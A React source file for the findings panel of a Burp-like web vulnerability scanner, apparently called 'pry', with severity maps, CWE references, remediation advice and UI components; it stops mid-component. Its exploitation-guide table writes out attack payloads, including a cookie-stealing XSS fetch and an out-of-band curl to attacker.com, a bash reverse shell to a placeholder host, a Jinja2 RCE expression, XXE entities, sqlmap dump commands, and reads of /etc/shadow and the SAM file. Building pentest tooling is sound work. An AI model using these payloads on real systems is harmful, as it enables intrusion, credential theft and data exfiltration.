import { useState, useEffect, useCallback, useMemo } from 'react'
import clsx from 'clsx'
import {
  Search, ScanSearch, ExternalLink, ChevronRight, ChevronDown,
  Play, Pause, Square, Download, Clock, Terminal, Send, Brain,
  Copy, Trash2, Shield, AlertTriangle, Upload,
  Check, X, Activity,
} from 'lucide-react'
import { useScannerStore } from '../../store/scannerStore'
import type { ScanTask, ScanExtraConfig } from '../../store/scannerStore'
import { useToastStore } from '../../store/toastStore'
import { useRepeaterStore } from '../../store/repeaterStore'
import { useIntruderStore } from '../../store/intruderStore'
import { useTrackerStore } from '../../store/trackerStore'
import { useAiStore } from '../../store/aiStore'
import { useInvestigationStore } from '../../store/investigationStore'
import { useNavigationStore } from '../../store/navigationStore'
import { SeverityBadge } from '../Common/SeverityBadge'
import { MonacoEditor } from '../Common/MonacoEditor'
import { Modal } from '../Common/Modal'
import { SplitPane } from '../Common/SplitPane'
import { InspectorView } from '../Common/InspectorView'
import { decodeBody, prettifyHttpMessage, toHex, showNonPrintable, isHtmlResponse, getHeaderValue } from '../../utils/decodeBody'
import { ContextMenu } from '../Common/ContextMenu'
import type { ContextMenuItem } from '../Common/ContextMenu'
import {
  clipboardSection, sep, copyAsSubmenu, sendToSection,
  openInBrowserItem, openInDomEditorItem, extensionsSubmenu,
} from '../../utils/contextMenuItems'
import { detectRawRequestLanguage, detectRawResponseLanguage, extractContentType } from '../../utils/detectLanguage'
import {
  parseRawRequest, parseRawResponse, writeClipboard, copyAsCurl,
} from '../../utils/copyAs'
import { scanner } from '../../../wailsjs/go/models'

// ---------------------------------------------------------------------------
// Reference data
// ---------------------------------------------------------------------------

const SEVERITY_ORDER = ['critical', 'high', 'medium', 'low', 'info'] as const

const SEVERITY_COLORS: Record<string, string> = {
  critical: 'text-red-400',
  high: 'text-burp-severity-high',
  medium: 'text-burp-severity-medium',
  low: 'text-burp-severity-low',
  info: 'text-burp-severity-info',
}

const SEVERITY_BG: Record<string, string> = {
  critical: 'bg-red-400/10 border-red-400/30',
  high: 'bg-orange-400/10 border-orange-400/30',
  medium: 'bg-yellow-400/10 border-yellow-400/30',
  low: 'bg-blue-400/10 border-blue-400/30',
  info: 'bg-gray-400/10 border-gray-400/30',
}

const CATEGORY_NAMES: Record<string, string> = {
  xss: 'Cross-Site Scripting',
  sqli: 'SQL Injection',
  cmdi: 'Command Injection',
  traversal: 'Path Traversal',
  ssrf: 'Server-Side Request Forgery',
  xxe: 'XML External Entity',
  ssti: 'Server-Side Template Injection',
  cors: 'CORS Misconfiguration',
  csrf: 'Cross-Site Request Forgery',
  security: 'Security Misconfiguration',
  jwt: 'JWT Weakness',
  redirect: 'Open Redirect',
  host: 'Host Header Injection',
  http: 'HTTP Smuggling',
  cache: 'Cache Poisoning',
  info: 'Information Disclosure',
  rce: 'Remote Code Execution',
  authz: 'Broken Access Control',
  misconfig: 'Security Misconfiguration',
  header: 'Security Headers',
  ratelimit: 'Rate Limiting',
  graphql: 'GraphQL',
  nosqli: 'NoSQL Injection',
  injection: 'Injection',
  upload: 'File Upload',
  transform: 'Transform',
  idor: 'Insecure Direct Object Reference',
  passive: 'Passive Checks',
}

const CWE_MAP: Record<string, { cwe: string; owasp: string; cvss: string }> = {
  'xss-reflected':         { cwe: 'CWE-79',   owasp: 'A03:2021 Injection',                cvss: '6.1' },
  'xss-dom-sinks':         { cwe: 'CWE-79',   owasp: 'A03:2021 Injection',                cvss: '6.1' },
  'xss-tag-injection':     { cwe: 'CWE-79',   owasp: 'A03:2021 Injection',                cvss: '6.1' },
  'sqli-error':            { cwe: 'CWE-89',   owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'sqli-boolean':          { cwe: 'CWE-89',   owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'sqli-time':             { cwe: 'CWE-89',   owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'sqli-union':            { cwe: 'CWE-89',   owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'cmdi-pipe':             { cwe: 'CWE-78',   owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'cmdi-semicolon':        { cwe: 'CWE-78',   owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'traversal-linux':       { cwe: 'CWE-22',   owasp: 'A01:2021 Broken Access Control',    cvss: '7.5' },
  'traversal-windows':     { cwe: 'CWE-22',   owasp: 'A01:2021 Broken Access Control',    cvss: '7.5' },
  'ssrf':                  { cwe: 'CWE-918',  owasp: 'A10:2021 SSRF',                     cvss: '7.5' },
  'xxe':                   { cwe: 'CWE-611',  owasp: 'A05:2021 Misconfiguration',         cvss: '7.5' },
  'ssti-jinja':            { cwe: 'CWE-1336', owasp: 'A03:2021 Injection',                cvss: '9.8' },
  'cors-misconfiguration': { cwe: 'CWE-942',  owasp: 'A05:2021 Misconfiguration',         cvss: '5.3' },
  'csrf-missing':          { cwe: 'CWE-352',  owasp: 'A01:2021 Broken Access Control',    cvss: '4.3' },
  'security-headers':      { cwe: 'CWE-693',  owasp: 'A05:2021 Misconfiguration',         cvss: '3.7' },
  'jwt-weakness':          { cwe: 'CWE-347',  owasp: 'A02:2021 Cryptographic Failures',   cvss: '7.5' },
  'redirect-param':        { cwe: 'CWE-601',  owasp: 'A01:2021 Broken Access Control',    cvss: '4.7' },
  'host-header-injection': { cwe: 'CWE-644',  owasp: 'A05:2021 Misconfiguration',         cvss: '5.3' },
  'http-smuggling':        { cwe: 'CWE-444',  owasp: 'A05:2021 Misconfiguration',         cvss: '7.5' },
  'cache-poisoning':       { cwe: 'CWE-349',  owasp: 'A05:2021 Misconfiguration',         cvss: '6.5' },
  'info-disclosure':       { cwe: 'CWE-200',  owasp: 'A01:2021 Broken Access Control',    cvss: '5.3' },
  'security-misconfig':    { cwe: 'CWE-16',   owasp: 'A05:2021 Misconfiguration',         cvss: '5.0' },
}

const EXPLOITATION_GUIDES: Record<string, string[]> = {
  'xss-reflected': [
    '1. Navigate to the vulnerable URL with the reflected parameter',
    '2. Inject payload: <script>alert(document.cookie)</script>',
    '3. If alert fires, XSS is confirmed',
    '4. For cookie theft: <script>fetch("http://attacker.com/?c="+document.cookie)</script>',
    '5. Use pry Intruder to fuzz for WAF bypass payloads',
  ],
  'xss-dom-sinks': [
    '1. Identify the DOM sink (innerHTML, document.write, eval, etc.)',
    '2. Trace data flow from source to sink in browser DevTools',
    '3. Inject payload through the identified source (URL hash, query param, postMessage)',
    '4. Verify execution by checking DOM modifications',
    '5. Test with different payload encodings to bypass client-side filters',
  ],
  'xss-tag-injection': [
    '1. Verify the injection point allows HTML tag insertion',
    '2. Try basic tag: <img src=x onerror=alert(1)>',
    '3. If filtered, try event handlers: <svg onload=alert(1)>',
    '4. Test attribute injection: " onfocus=alert(1) autofocus="',
    '5. Escalate with pry Intruder using XSS payload wordlists',
  ],
  'sqli-error': [
    "1. Confirm injection point with single quote: id=1'",
    '2. Determine DB type from error message (MySQL, PostgreSQL, MSSQL, Oracle)',
    '3. Run: sqlmap -u "URL" --dbs --level=3 --risk=2',
    '4. Extract tables: sqlmap -u "URL" -D dbname --tables',
    '5. Dump data: sqlmap -u "URL" -D dbname -T users --dump',
  ],
  'sqli-boolean': [
    "1. Confirm boolean condition: id=1 AND 1=1 (true) vs id=1 AND 1=2 (false)",
    '2. Compare response lengths or content differences',
    '3. Use sqlmap with --technique=B for boolean-based extraction',
    '4. Extract schema: sqlmap -u "URL" --technique=B --dbs',
    '5. Use pry Intruder to automate true/false payload testing',
  ],
  'sqli-time': [
    "1. Confirm with time delay: id=1; WAITFOR DELAY '0:0:5'-- (MSSQL)",
    "2. MySQL: id=1 AND SLEEP(5)--",
    '3. Measure response time differences to confirm injection',
    '4. Use sqlmap with --technique=T for time-based extraction',
    '5. Note: Time-based extraction is slow; prefer error-based if available',
  ],
  'sqli-union': [
    "1. Determine column count: ORDER BY 1--, ORDER BY 2--, etc.",
    '2. Find displayable columns: UNION SELECT 1,2,3,...--',
    '3. Extract version: UNION SELECT 1,@@version,3--',
    '4. List databases: UNION SELECT 1,schema_name,3 FROM information_schema.schemata--',
    '5. Dump tables and data using the identified column positions',
  ],
  'traversal-linux': [
    '1. Confirm traversal: ../../../../../../etc/passwd',
    '2. Read sensitive files: /etc/shadow, /etc/hosts, /proc/self/environ',
    '3. Look for application configs: ../config/database.yml, ../.env',
    '4. Try null byte bypass: ../../etc/passwd%00.png',
    '5. Use pry Intruder with path traversal wordlists for deeper enumeration',
  ],
  'traversal-windows': [
    '1. Confirm traversal: ..\\..\\..\\..\\windows\\win.ini',
    '2. Read sensitive files: ..\\..\\boot.ini, ..\\..\\windows\\system32\\config\\sam',
    '3. Try encoding bypasses: %2e%2e%5c, %252e%252e%255c',
    '4. Check for UNC path access: \\\\attacker.com\\share\\file',
    '5. Attempt to access web.config or applicationHost.config for credentials',
  ],
  'cmdi-pipe': [
    '1. Confirm injection: | id (Unix) or | whoami (Windows)',
    '2. Establish reverse shell: | bash -i >& /dev/tcp/ATTACKER/PORT 0>&1',
    '3. Exfiltrate data: | cat /etc/passwd | base64',
    '4. Check for restricted shell and attempt breakout',
    '5. Use pry Intruder to test various command separators',
  ],
  'cmdi-semicolon': [
    '1. Confirm injection: ; id or ; whoami',
    '2. Chain commands: ; ls -la /etc/ ; cat /etc/passwd',
    '3. If semicolon filtered, try: && id, || id, \\n id, `id`',
    '4. Attempt out-of-band: ; curl http://attacker.com/$(whoami)',
    '5. Escalate with reverse shell payload for persistent access',
  ],
  'ssrf': [
    '1. Confirm SSRF by requesting an attacker-controlled server',
    '2. Scan internal network: http://127.0.0.1:PORT, http://169.254.169.254/',
    '3. Access cloud metadata: http://169.254.169.254/latest/meta-data/',
    '4. Try protocol smuggling: gopher://, dict://, file:///',
    '5. Bypass filters with DNS rebinding or alternative IP representations',
  ],
  'xxe': [
    '1. Confirm XXE with local file read: <!ENTITY xxe SYSTEM "file:///etc/passwd">',
    '2. Test for out-of-band: <!ENTITY xxe SYSTEM "http://attacker.com/">',
    '3. Attempt SSRF via XXE to access internal services',
    '4. Try parameter entities for blind XXE exfiltration',
    '5. Test with different XML parsers and encoding tricks',
  ],
  'ssti-jinja': [
    '1. Confirm injection: {{7*7}} should return 49',
    '2. Identify template engine: {{config}} (Jinja2), ${7*7} (Freemarker)',
    '3. Jinja2 RCE: {{request.application.__globals__.__builtins__.__import__("os").popen("id").read()}}',
    '4. Read files: {{"".__class__.__mro__[1].__subclasses__()}} to find file reader',
    '5. Escalate to full RCE and establish persistence',
  ],
  'cors-misconfiguration': [
    '1. Verify: send Origin header with attacker domain, check Access-Control-Allow-Origin',
    '2. Test wildcard: Origin: null (some servers reflect "null")',
    '3. Test subdomain: Origin: https://evil.target.com',
    '4. Craft PoC HTML page that makes cross-origin requests with credentials',
    '5. Demonstrate data exfiltration from authenticated endpoints',
  ],
  'csrf-missing': [
    '1. Confirm no CSRF token in form or missing SameSite cookie attribute',
    '2. Create PoC HTML form that auto-submits to the target action',
    '3. Test with an authenticated session in a different browser tab',
    '4. Check if the server validates Referer/Origin headers',
    '5. For JSON APIs: test Content-Type: text/plain to bypass CORS preflight',
  ],
  'security-headers': [
    '1. Review missing headers: CSP, X-Frame-Options, X-Content-Type-Options',
    '2. Test clickjacking if X-Frame-Options missing: create iframe PoC',
    '3. Test MIME sniffing if X-Content-Type-Options missing',
    '4. Verify Strict-Transport-Security (HSTS) configuration',
    '5. Check for overly permissive CSP directives (unsafe-inline, unsafe-eval)',
  ],
  'jwt-weakness': [
    '1. Decode JWT payload at jwt.io to inspect claims',
    '2. Test algorithm confusion: change alg to "none" and remove signature',
    '3. Test RS256→HS256 attack: sign with public key as HMAC secret',
    '4. Check for weak signing secret with jwt-cracker or hashcat',
    '5. Test claim manipulation: change role, sub, or exp fields',
  ],
  'redirect-param': [
    '1. Confirm redirect: ?redirect=https://evil.com',
    '2. Test bypass: ?redirect=//evil.com, ?redirect=https://target.com.evil.com',
    '3. Try protocol-relative: ?redirect=//evil.com/phish',
    '4. Create phishing PoC leveraging the trusted domain',
    '5. Test for header injection via CRLF in redirect parameter',
  ],
  'host-header-injection': [
    '1. Inject attacker domain in Host header and check response',
    '2. Test password reset: poison Host header to redirect reset links',
    '3. Try X-Forwarded-Host, X-Host, X-Forwarded-Server headers',
    '4. Check for web cache poisoning via Host header manipulation',
    '5. Test with absolute URL in request line to bypass Host validation',
  ],
  'http-smuggling': [
    '1. Test CL.TE: send Transfer-Encoding with Content-Length mismatch',
    '2. Test TE.CL: reverse mismatch between front-end and back-end',
    '3. Use differential response timing to confirm smuggling',
    '4. Attempt to poison other users requests via smuggled prefix',
    '5. Escalate to cache poisoning or credential capture',
  ],
  'cache-poisoning': [
    '1. Identify unkeyed inputs (headers, cookies) reflected in response',
    '2. Inject XSS payload via unkeyed header (X-Forwarded-Host, etc.)',
    '3. Verify the poisoned response is cached and served to others',
    '4. Test cache key normalization differences',
    '5. Exploit via pry Repeater to control exact headers',
  ],
  'info-disclosure': [
    '1. Review disclosed information: version numbers, paths, stack traces',
    '2. Search for known CVEs matching disclosed software versions',
    '3. Use disclosed paths to enumerate hidden endpoints',
    '4. Check for sensitive data in error messages or debug output',
    '5. Document all findings for the penetration test report',
  ],
  'security-misconfig': [
    '1. Identify the specific misconfiguration (debug mode, default creds, etc.)',
    '2. Test default credentials if admin interfaces are exposed',
    '3. Check for directory listing and exposed configuration files',
    '4. Verify unnecessary HTTP methods (PUT, DELETE, TRACE)',
    '5. Test for verbose error messages that leak implementation details',
  ],
}

const REMEDIATION_MAP: Record<string, string[]> = {
  'xss-reflected':         ['Encode all user input before rendering in HTML context', 'Implement Content-Security-Policy header with strict directives', 'Use HttpOnly and Secure cookie flags', 'Apply context-aware output encoding (HTML, JS, URL, CSS)'],
  'xss-dom-sinks':         ['Avoid dangerous DOM APIs (innerHTML, document.write, eval)', 'Use textContent instead of innerHTML for text insertion', 'Sanitize data before passing to DOM sinks', 'Implement Trusted Types policy'],
  'xss-tag-injection':     ['Validate and sanitize all user input server-side', 'Use allowlist-based HTML sanitization libraries', 'Implement strict Content-Security-Policy', 'Encode output in the appropriate context'],
  'sqli-error':            ['Use parameterized queries / prepared statements exclusively', 'Implement an ORM with proper escaping', 'Apply least-privilege database accounts', 'Disable detailed error messages in production'],
  'sqli-boolean':          ['Use parameterized queries / prepared statements', 'Implement input validation with strict type checking', 'Use stored procedures with parameterized inputs', 'Apply WAF rules as defense-in-depth'],
  'sqli-time':             ['Use parameterized queries / prepared statements', 'Set database query timeouts', 'Monitor for anomalous query execution times', 'Apply input validation and type checking'],
  'sqli-union':            ['Use parameterized queries / prepared statements', 'Restrict database user permissions to minimum required', 'Remove UNION privileges from application database accounts', 'Implement column-level access controls'],
  'traversal-linux':       ['Validate and canonicalize file paths before use', 'Use a chroot jail or container isolation', 'Implement allowlist for permitted file paths', 'Remove filesystem access from web application where possible'],
  'traversal-windows':     ['Validate and canonicalize file paths using Path.GetFullPath()', 'Restrict application to specific directory with ACLs', 'Block path traversal sequences at WAF level', 'Use file IDs instead of user-supplied filenames'],
  'cmdi-pipe':             ['Never pass user input to system shell commands', 'Use language-native APIs instead of shell execution', 'If shell required, use strict allowlist validation', 'Implement sandboxing (seccomp, AppArmor) for defense-in-depth'],
  'cmdi-semicolon':        ['Avoid system() and exec() with user-controlled input', 'Use parameterized command execution APIs', 'Apply strict input validation with character allowlists', 'Run application with minimal OS privileges'],
  'ssrf':                  ['Validate and allowlist destination URLs/IPs', 'Block requests to internal/private IP ranges', 'Use a dedicated egress proxy for outbound requests', 'Disable unnecessary URL schemes (file://, gopher://, dict://)'],
  'xxe':                   ['Disable external entity processing in XML parser', 'Use JSON instead of XML where possible', 'Validate XML against a strict schema (XSD)', 'Keep XML parser libraries up to date'],
  'ssti-jinja':            ['Never pass user input directly into template strings', 'Use a sandboxed template environment', 'Implement strict input validation', 'Use logic-less templates where possible'],
  'cors-misconfiguration': ['Implement strict Origin allowlist validation', 'Never reflect arbitrary Origin headers', 'Avoid Access-Control-Allow-Credentials with wildcard origins', 'Review CORS policy for all sensitive endpoints'],
  'csrf-missing':          ['Implement anti-CSRF tokens (synchronizer token pattern)', 'Set SameSite=Strict or SameSite=Lax on session cookies', 'Validate Origin and Referer headers', 'Use custom request headers for API endpoints'],
  'security-headers':      ['Add Content-Security-Policy with strict directives', 'Set X-Content-Type-Options: nosniff', 'Set X-Frame-Options: DENY or SAMEORIGIN', 'Enable Strict-Transport-Security with long max-age'],
  'jwt-weakness':          ['Use strong signing algorithms (RS256, ES256)', 'Enforce algorithm validation server-side (reject "none")', 'Use strong, randomly generated signing secrets (256+ bits)', 'Implement proper token expiration and rotation'],
  'redirect-param':        ['Validate redirect URLs against an allowlist of domains', 'Use relative paths instead of full URLs for redirects', 'Map redirect targets to IDs instead of passing URLs', 'Display a warning page before redirecting to external domains'],
  'host-header-injection': ['Validate Host header against expected values', 'Use a hardcoded server name for URL generation', 'Configure web server to reject requests with unexpected Host headers', 'Avoid using Host header in security-sensitive operations'],
  'http-smuggling':        ['Normalize Transfer-Encoding handling across all proxies', 'Disable HTTP/1.1 connection reuse where possible', 'Use HTTP/2 end-to-end to eliminate ambiguity', 'Configure front-end to normalize ambiguous requests'],
  'cache-poisoning':       ['Include all reflected headers in cache key', 'Validate and sanitize all headers before use', 'Use Cache-Control: private for sensitive responses', 'Implement cache key normalization'],
  'info-disclosure':       ['Remove version information from response headers', 'Disable stack traces and debug output in production', 'Implement generic error pages', 'Review and remove unnecessary technical details from responses'],
  'security-misconfig':    ['Disable debug mode and unnecessary features in production', 'Change all default credentials and remove default accounts', 'Implement security hardening guides for all components', 'Conduct regular configuration audits'],
}

const DESCRIPTION_MAP: Record<string, string> = {
  'xss-reflected':         'The application reflects user input in the HTTP response without proper sanitization or encoding, allowing injection of arbitrary JavaScript that executes in the victim\'s browser context.',
  'xss-dom-sinks':         'User-controllable data flows into a dangerous DOM API (sink) without sanitization, enabling JavaScript execution through client-side code manipulation.',
  'xss-tag-injection':     'The application allows injection of arbitrary HTML tags into the page, which can be leveraged to execute JavaScript via event handlers or script elements.',
  'sqli-error':            'The application includes user input in SQL queries without proper parameterization, and database error messages are reflected in responses, confirming the injection vector.',
  'sqli-boolean':          'The application is vulnerable to boolean-based blind SQL injection, where different application responses can be observed based on injected boolean conditions.',
  'sqli-time':             'The application is vulnerable to time-based blind SQL injection, where response time differences confirm that injected SQL commands are being executed.',
  'sqli-union':            'The application is vulnerable to UNION-based SQL injection, allowing an attacker to append additional SELECT queries to retrieve data from other database tables.',
  'traversal-linux':       'The application allows path traversal sequences (../) that enable reading arbitrary files from the server filesystem outside the intended directory.',
  'traversal-windows':     'The application allows Windows path traversal sequences (..\\) that enable reading arbitrary files from the server filesystem.',
  'cmdi-pipe':             'User input is passed to a system shell command and pipe characters (|) are not filtered, allowing arbitrary command execution on the server.',
  'cmdi-semicolon':        'User input is passed to a system shell command and semicolons (;) are not filtered, enabling command chaining and arbitrary execution.',
  'ssrf':                  'The application makes server-side HTTP requests to user-specified URLs without proper validation, enabling access to internal services and cloud metadata endpoints.',
  'xxe':                   'The XML parser processes external entity declarations, allowing an attacker to read local files, perform SSRF, or cause denial of service.',
  'ssti-jinja':            'User input is directly embedded into server-side templates and evaluated, enabling arbitrary code execution through template expression injection.',
  'cors-misconfiguration': 'The CORS policy reflects arbitrary Origin headers or uses overly permissive settings, allowing unauthorized cross-origin access to sensitive data.',
  'csrf-missing':          'State-changing requests lack CSRF protection (no token, no SameSite cookie), enabling attackers to forge requests on behalf of authenticated users.',
  'security-headers':      'The application is missing critical security headers that provide defense-in-depth against common web attacks.',
  'jwt-weakness':          'The JWT implementation has cryptographic weaknesses that may allow token forgery, algorithm confusion attacks, or brute-force of weak signing secrets.',
  'redirect-param':        'The application redirects users to URLs specified in request parameters without validation, enabling phishing attacks through trusted domain URLs.',
  'host-header-injection': 'The application trusts the Host header for generating URLs or routing decisions, enabling cache poisoning, password reset poisoning, or SSRF.',
  'http-smuggling':        'Differences in HTTP request parsing between front-end and back-end servers allow smuggling of requests, potentially poisoning other users\' sessions.',
  'cache-poisoning':       'Unkeyed inputs (headers, cookies) are reflected in cached responses, allowing an attacker to serve malicious content to other users via the cache.',
  'info-disclosure':       'The application exposes sensitive technical information such as software versions, internal paths, stack traces, or configuration details.',
  'security-misconfig':    'The application or its infrastructure has security misconfigurations that weaken the overall security posture and may expose additional attack surface.',
}

const allCategories = [
  'xss', 'sqli', 'traversal', 'cmdi', 'redirect', 'ssti', 'header', 'cors',
  'info', 'ssrf', 'xxe', 'authz', 'misconfig', 'csrf', 'cache', 'smuggling',
  'jwt', 'ratelimit', 'graphql', 'nosqli', 'injection', 'rce', 'upload',
  'transform', 'idor', 'passive',
]

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function getCategoryFromCheckName(checkName: string): string {
  const idx = checkName.indexOf('-')
  return idx > 0 ? checkName.substring(0, idx) : checkName
}

function getHostname(url: string): string {
  try { return new URL(url).hostname } catch { return url }
}

function getConfidence(checkName: string): 'Certain' | 'Firm' | 'Tentative' {
  const n = checkName.toLowerCase()
  if (n.includes('error') || n.includes('reflected') || n.includes('pipe') || n.includes('semicolon') || n.includes('union')) return 'Certain'
  if (n.includes('time') || n.includes('blind') || n.includes('boolean') || n.includes('dom-sinks')) return 'Tentative'
  return 'Firm'
}

function getCweInfo(checkName: string): { cwe: string; owasp: string; cvss: string } | null {
  if (CWE_MAP[checkName]) return CWE_MAP[checkName]
  const cat = getCategoryFromCheckName(checkName)
  const fallbackKey = Object.keys(CWE_MAP).find((k) => k.startsWith(cat + '-'))
  return fallbackKey ? CWE_MAP[fallbackKey] : null
}

function getExploitGuide(checkName: string): string[] {
  if (EXPLOITATION_GUIDES[checkName]) return EXPLOITATION_GUIDES[checkName]
  const cat = getCategoryFromCheckName(checkName)
  const fallbackKey = Object.keys(EXPLOITATION_GUIDES).find((k) => k.startsWith(cat + '-'))
  return fallbackKey ? EXPLOITATION_GUIDES[fallbackKey] : []
}

function getRemediation(checkName: string): string[] {
  if (REMEDIATION_MAP[checkName]) return REMEDIATION_MAP[checkName]
  const cat = getCategoryFromCheckName(checkName)
  const fallbackKey = Object.keys(REMEDIATION_MAP).find((k) => k.startsWith(cat + '-'))
  return fallbackKey ? REMEDIATION_MAP[fallbackKey] : []
}

function getDescription(finding: scanner.Finding): string {
  if (finding.description) return finding.description
  if (DESCRIPTION_MAP[finding.check_name]) return DESCRIPTION_MAP[finding.check_name]
  const cat = getCategoryFromCheckName(finding.check_name)
  const fallbackKey = Object.keys(DESCRIPTION_MAP).find((k) => k.startsWith(cat + '-'))
  return fallbackKey ? DESCRIPTION_MAP[fallbackKey] : `Vulnerability detected by check: ${finding.check_name}`
}

function buildRawRequest(finding: scanner.Finding): string {
  // Prefer the actual request the scanner sent, when the check captured it.
  if (finding.raw_request && finding.raw_request.trim()) return finding.raw_request
  try {
    const parsed = new URL(finding.url)
    const host = parsed.host
    // The parameter label may encode where the param lives, e.g.
    // "id (POST body)", "name (JSON body)", "next (query)".
    const rawParam = finding.parameter || ''
    const location = (rawParam.match(/\(([^)]+)\)\s*$/)?.[1] || '').toLowerCase()
    const paramName = rawParam.replace(/\s*\([^)]*\)\s*$/, '').trim()
    const payload = finding.payload || ''
    const ua = 'User-Agent: pry/1.0 Security Scanner\r\nAccept: */*'

    const isJSON = location.includes('json')
    const isBody = location.includes('body') || location.includes('post')

    if (paramName && payload && (isJSON || isBody)) {
      // Reconstruct a POST with the correct content-type and length so
      // "Send to Repeater/Intruder" replays the request that found the issue.
      const body = isJSON
        ? JSON.stringify({ [paramName]: payload })
        : `${encodeURIComponent(paramName)}=${encodeURIComponent(payload)}`
      const ctype = isJSON ? 'application/json' : 'application/x-www-form-urlencoded'
      const len = new TextEncoder().encode(body).length
      const path = parsed.pathname + parsed.search
      return `POST ${path} HTTP/1.1\r\nHost: ${host}\r\n${ua}\r\n` +
        `Content-Type: ${ctype}\r\nContent-Length: ${len}\r\n\r\n${body}`
    }

    // GET: make sure the injected parameter is present in the query string.
    if (paramName && payload && !parsed.searchParams.has(paramName)) {
      parsed.searchParams.set(paramName, payload)
    }
    const path = parsed.pathname + parsed.search
    return `GET ${path} HTTP/1.1\r\nHost: ${host}\r\n${ua}\r\n\r\n`
  } catch {
    return 'GET / HTTP/1.1\r\nHost: unknown\r\n\r\n'
  }
}

/** True when a string looks like a real HTTP response (starts with a status line). */
function looksLikeHttpResponse(s: string | undefined): boolean {
  return /^HTTP\/\d/.test((s || '').trim())
}

/** Fallback for response sub-tabs when the check captured no HTTP response —
 *  shows the evidence as plain text instead of parsing a non-HTTP string as HTTP. */
function RespNonHttp({ evidence }: { evidence: string | undefined }) {
  return (
    <div className="h-full flex flex-col">
      <div className="px-2 py-1 text-[10px] text-burp-text-muted border-b border-burp-border shrink-0">
        No raw HTTP response captured for this check — showing evidence.
      </div>
      <div className="flex-1 min-h-0">
        <MonacoEditor value={evidence || '(no response captured)'} language="text" readOnly height="100%" wordWrap />
      </div>
    </div>
  )
}

function formatDuration(ms: number): string {
  if (ms < 1000) return `${ms}ms`
  const s = Math.floor(ms / 1000)
  if (s < 60) return `${s}s`
  const m = Math.floor(s / 60)
  const rem = s % 60
  return `${m}m ${rem}s`
}

interface FindingsTreeNode {
  severity: string
  categories: {
    name: string
    displayName: string
    findings: scanner.Finding[]
  }[]
  total: number
}

function buildFindingsTree(findings: scanner.Finding[]): FindingsTreeNode[] {
  const bySeverity = new Map<string, Map<string, scanner.Finding[]>>()

  for (const f of findings) {
    const sev = f.severity.toLowerCase()
    if (!bySeverity.has(sev)) bySeverity.set(sev, new Map())
    const cat = getCategoryFromCheckName(f.check_name)
    const catMap = bySeverity.get(sev)!
    if (!catMap.has(cat)) catMap.set(cat, [])
    catMap.get(cat)!.push(f)
  }

  return SEVERITY_ORDER
    .filter((sev) => bySeverity.has(sev))
    .map((sev) => {
      const catMap = bySeverity.get(sev)!
      const categories = Array.from(catMap.entries())
        .sort(([, a], [, b]) => b.length - a.length)
        .map(([name, catFindings]) => ({
          name,
          displayName: CATEGORY_NAMES[name] || name,
          findings: catFindings,
        }))
      return {
        severity: sev,
        categories,
        total: categories.reduce((sum, c) => sum + c.findings.length, 0),
      }
    })
}

// ---------------------------------------------------------------------------
// Sub-components
// ---------------------------------------------------------------------------

function DetailSection({ title, defaultOpen = true, children }: {
  title: string
  defaultOpen?: boolean
  children: React.ReactNode
}) {
  const [isOpen, setIsOpen] = useState(defaultOpen)
  return (
    <div className="border border-burp-border rounded overflow-hidden">
      <button
        onClick={() => setIsOpen(!isOpen)}
        className="w-full flex items-center gap-2 px-3 py-1.5 bg-burp-sidebar text-xs font-semibold text-burp-text-bright hover:bg-burp-selected transition-colors"
      >
        <ChevronRight size={12} className={clsx('transition-transform', isOpen && 'rotate-90')} />
        {title}
      </button>
      {isOpen && <div className="p-3">{children}</div>}
    </div>
  )
}

function ScanStatisticsBar({ findings, checkCount }: { findings: scanner.Finding[]; checkCount: number }) {
  const counts = useMemo(() => {
    const c: Record<string, number> = { critical: 0, high: 0, medium: 0, low: 0, info: 0 }
    for (const f of findings) {
      const sev = f.severity.toLowerCase()
      if (sev in c) c[sev]++
      else c.info++
    }
    return c
  }, [findings])

  return (
    <div className="flex items-center gap-1 px-3 py-1 bg-burp-bg border-b border-burp-border text-[10px] font-mono shrink-0 flex-wrap">
      {SEVERITY_ORDER.map((sev) => (
        <span key={sev} className={clsx('px-1.5 py-0.5 rounded', SEVERITY_COLORS[sev])}>
          {sev.charAt(0).toUpperCase() + sev.slice(1)}: {counts[sev]}
        </span>
      ))}
      <span className="text-burp-text-muted mx-1">│</span>
      <span className="text-burp-text">Total: {findings.length}</span>
      <span className="text-burp-text-muted mx-1">│</span>
      <span className="text-burp-text-muted">Active Checks: {checkCount > 0 ? checkCount : '—'}</span>
    </div>
  )
}

function ScanQueueTable({ scanQueue, onRemove }: {
  scanQueue: ScanTask[]
  onRemove: (id: string) => void
}) {
  const [collapsed, setCollapsed] = useState(false)
  if (scanQueue.length === 0) return null

  const activeCount = scanQueue.filter((t) => t.status === 'running').length
  const totalFindings = scanQueue.reduce((s, t) => s + t.findingsCount, 0)

  return (
    <div className="border-b border-burp-border shrink-0">
      <button
        onClick={() => setCollapsed(!collapsed)}
        className="w-full flex items-center gap-2 px-3 py-1.5 bg-burp-sidebar hover:bg-burp-selected transition-colors text-xs"
      >
        <ChevronRight size={12} className={clsx('transition-transform', !collapsed && 'rotate-90')} />
        <Activity size={12} className="text-burp-accent" />
        <span className="font-semibold text-burp-text-bright">
          Scan Queue ({scanQueue.length})
        </span>
        <span className="text-burp-text-muted">
          Active: {activeCount} │ Findings: {totalFindings}
        </span>
      </button>

      {!collapsed && (
        <div className="max-h-40 overflow-y-auto">
          <table className="w-full text-xs border-collapse">
            <thead className="bg-burp-bg sticky top-0 z-10">
              <tr>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium w-8">#</th>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium">Target</th>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium w-20">Profile</th>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium w-20">Status</th>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium w-36">Progress</th>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium w-16">Time</th>
                <th className="text-left px-3 py-1 text-burp-text-muted font-medium w-12">Hits</th>
                <th className="px-2 py-1 w-8" />
              </tr>
            </thead>
            <tbody>
              {scanQueue.map((task, i) => (
                <ScanQueueRow key={task.id} task={task} index={i + 1} onRemove={onRemove} />
              ))}
            </tbody>
          </table>
        </div>
      )}
    </div>
  )
}

function ScanQueueRow({ task, index, onRemove }: {
  task: ScanTask
